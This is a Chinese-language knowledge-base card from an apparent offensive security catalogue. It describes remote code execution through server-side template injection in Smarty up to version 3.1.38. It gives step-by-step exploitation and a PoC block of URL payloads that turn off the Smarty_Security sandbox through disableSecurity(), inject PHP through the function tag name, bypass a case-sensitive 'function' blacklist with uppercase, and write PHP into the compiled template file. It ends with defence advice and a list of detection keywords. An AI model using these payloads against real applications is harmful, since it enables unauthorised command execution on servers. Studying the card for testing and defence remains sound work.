---
id: web-generic-ssti-smarty-disable-security-template-object-function-tag-rce
title: Smarty SSTI 沙盒/黑名单绕过：template_object->smarty->disableSecurity 关闭安全策略，{function name=...} 函数名注入 PHP 代码
type: scenario
domain: web
path: web/generic/ssti
technique: smarty-disable-security-function-tag-injection
aliases:
- Smarty disableSecurity
- Smarty 沙盒绕过
- smarty.template_object
- Smarty function 标签注入
- function name 代码注入
- strstr 大小写绕过 blacklist
- Smarty 3.1.38 payload
tags:
- ssti
- php
- smarty
- sandbox-bypass
- code-injection
- function-tag
- blacklist
- rce
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-15'
updated: '2026-11-15'
affected_versions: Smarty <= 3.1.38（原文：在 <=3.1.38 的条件下给出 PoC）
verification:
  verified_by: verifier-V827
  verified_at: '2026-11-15T19:15:20+08:00'
  notes: 已对照原文与6张截图核对：高版本三条 PoC（WriteFile 写编译文件、disableSecurity()->display string、{function name} 注入）与原文在 <=3.1.38 条件下给出的 payload 一致；图6 证实补丁位于 smarty_internal_templatebase.php 的 Smarty_Internal_TemplateBase::_execute 且为 strstr($template,'function') die('bad hacker')，与卡片的大小写绕过机制一致；图5 的 bad hacker 拦截、图2 CISCN flag、图3 {php} 禁用、图4 source->filepath str_replace('*/','* /') 修复均核对无误。按原文明确条件补设 affected_versions=Smarty <= 3.1.38（worker 原先遗漏）。dedup 最高候选 smarty-direct-rce-v4-v5-bypass 为 related/new（本卡侧重 disableSecurity/function 标签），理由成立。未验证点：disableSecurity 与 function 大写绕过无完整执行截图，未实测。
---

## 一句话结论

当用户输入可控 Smarty 模板源码且启用了 `Smarty_Security` 沙盒时，模板表达式可以沿 `$smarty.template_object->smarty` 取到 Smarty 引擎对象并调用 `disableSecurity()` 把安全策略置空，再 `display('string:{system(\'id\')}')` 渲染字符串模板执行命令；同一版本区间（≤3.1.38）还能用 `{function name='rce(){};system("id");function+'}{/function}` 在函数名里注入 PHP 代码。若开发者用 `strstr($template,'function')` 做黑名单，因 `strstr` 区分大小写，把 `function` 写成大写即可绕过。

## 原理

- **模板内可达引擎对象**：Smarty 3 在模板运行环境里暴露 `$smarty`，其中 `$smarty.template_object` 是当前 `Smarty_Internal_Template`，其 `smarty` 属性就是 Smarty 引擎实例。`enableSecurity()` 的实现是把 `$this->security_policy` 设为 `Smarty_Security` 对象，`disableSecurity()` 则将其置为 `null`；模板表达式调用后者，等效于运行时关闭沙盒。
- **关闭后重新渲染**：`$smarty.template_object->smarty->disableSecurity()->display('string:{system(\'id\')}')` 在同一个请求里关闭安全策略并立即渲染新的 `string:` 模板，此时 `{system('id')}` 不再受 php_functions/static_classes 等限制，直接执行命令。
- **function 标签名代码注入**：Smarty 的 `{function name=...}` 在编译期按 name 生成 PHP 函数定义。若 name 未过滤，`name='rce(){};system("id");function+'` 会把注入的 PHP 语句拼进编译产物，函数体被提前闭合后 `system("id")` 在模板执行时运行（文章标注适用 ≤3.1.38）。
- **黑名单大小写绕过**：补丁在 `Smarty_Internal_TemplateBase::_execute()` 中用 `if (strstr($template,'function')) die('bad hacker');` 拦截。`strstr` 区分大小写，而 Smarty 的标签名解析不区分大小写，因此 `{FUNCTION ...}` 能通过检查并被当作 function 标签处理。
- **写编译文件变体**：`$smarty.template_object->compiled->filepath` 可拿到当前模板编译文件的绝对路径，再用 `Smarty_Internal_Runtime_WriteFile::writeFile($fp,'<?php phpinfo();',$s)` 把 PHP 代码写进该编译文件，下次渲染 include 时执行（内部类静态方法在沙盒开启时仍可达）。
- **边界**：该链依赖模板表达式能访问 `template_object`/`smarty` 属性；不同 Smarty 版本/自定义补丁可能移除或限制；文章实测截图仅覆盖补丁拦截（bad hacker）与源码，disableSecurity 与 function 大写绕过未见完整执行截图，需按目标环境验证。

## 触发条件

- 应用把用户输入作为 Smarty 模板源码或模板资源名渲染（如 `$smarty->display($_GET['poc'])`，输入带 `string:` 前缀）。
- Smarty 版本在文章适用区间（≤3.1.38）；模板引擎暴露 `$smarty.template_object`，且未额外屏蔽 `smarty`/`template_object` 属性访问。
- 启用了 `Smarty_Security` 沙盒但允许模板表达式调用对象方法；或存在上述 `strstr` 一类大小写敏感的黑名单补丁。
- 编译目录/模板目录可写（写编译文件变体需要）。
- `disable_functions` 未禁用目标命令执行函数（沙盒关闭后仍需 PHP 层可调用）。

## 利用步骤

1. 用 `{7*7}`、`{$smarty.version}` 确认模板求值与 Smarty 版本。
2. 优先尝试直接写编译文件：`?poc=string:{$s=$smarty.template_object->smarty}{$fp=$smarty.template_object->compiled->filepath}{Smarty_Internal_Runtime_WriteFile::writeFile($fp,"<?php+phpinfo();",$s)}`，随后访问模板触发执行。
3. 若沙盒开启：`?poc=string:{$smarty.template_object->smarty->disableSecurity()->display('string:{system(\'id\')}')}`，在响应中查看命令输出。
4. 或使用 function 标签注入：`?poc=string:{function+name='rce(){};system("id");function+'}{/function}`。
5. 若返回 `bad hacker`（补丁拦截 `function`），将标签名改为大写 `{FUNCTION ...}` 重试。
6. 若 `display` 被禁用，可换 `fetch()` 渲染同一字符串模板。

## PoC

```text
# 关闭沙盒后执行命令
?poc=string:{$smarty.template_object->smarty->disableSecurity()->display('string:{system(\'id\')}')}

# function 标签名注入（≤3.1.38）
?poc=string:{function+name='rce(){};system("id");function+'}{/function}

# 被 strstr($template,'function') 拦截时大写绕过
?poc=string:{FUNCTION+name='rce(){};system("id");function+'}{/FUNCTION}

# 写编译文件（内部类静态方法）
?poc=string:{$s=$smarty.template_object->smarty}{$fp=$smarty.template_object->compiled->filepath}{Smarty_Internal_Runtime_WriteFile::writeFile($fp,"<?php+phpinfo();",$s)}
```

（URL 中的 `+` 会被解码为空格；实际发送需按目标编码。）

## 变体与关联

- 变体：`display` 被禁用时改用 `fetch('string:...')` 渲染字符串模板，效果相同。
- 变体：function 标签名注入可替换为任意 PHP 语句/写 shell 代码，不限于 `system("id")`。
- 关联：[[web-generic-ssti-smarty-direct-rce-v4-v5-bypass]]（Smarty 默认非沙箱直接 RCE 与 4/5 内部类静态方法绕过，本卡侧重 disableSecurity 关沙盒与 function 标签注入）；[[web-generic-ssti-smarty-cve-2017-1000480-display-template-name-comment-injection]]（模板名注释注入，另一条 Smarty 代码执行链）；[[web-generic-ssti-otcms-admin-template-smarty-rce]]（template_object→smarty→display string 的 CMS 实例，本卡为其通用化沙盒关闭链）；[[web-generic-ssti-twig-filter-map-reduce-callback-rce]]（Twig 过滤器回调 RCE）。

## 检测与防御

- 防御：不要渲染用户可控模板；必须使用时启用 `Smarty_Security` 并在渲染前对模板源码做白名单，禁止 `template_object`、`smarty`、`disableSecurity`、`display(`、`fetch(`、`{function`、`{php` 等语法。
- 修复：升级 Smarty 到修复版本；检查自定义补丁中的 `strstr`/`strpos` 黑名单，改为大小写不敏感（`stripos`）并归一化模板大小写后再校验；不要把黑名单作为唯一防线。
- 权限：编译目录与模板目录不可被 Web 进程随意写入；禁用危险函数并限制 `disable_functions` 之外的执行面。
- 检测：模板输入中出现 `disableSecurity`、`template_object`、`compiled->filepath`、`WriteFile::writeFile`、`{function name=`、`{FUNCTION`；响应返回 `bad hacker` 说明补丁被触发，需排查同源绕过尝试；编译文件内容出现非模板生成的 PHP 代码。
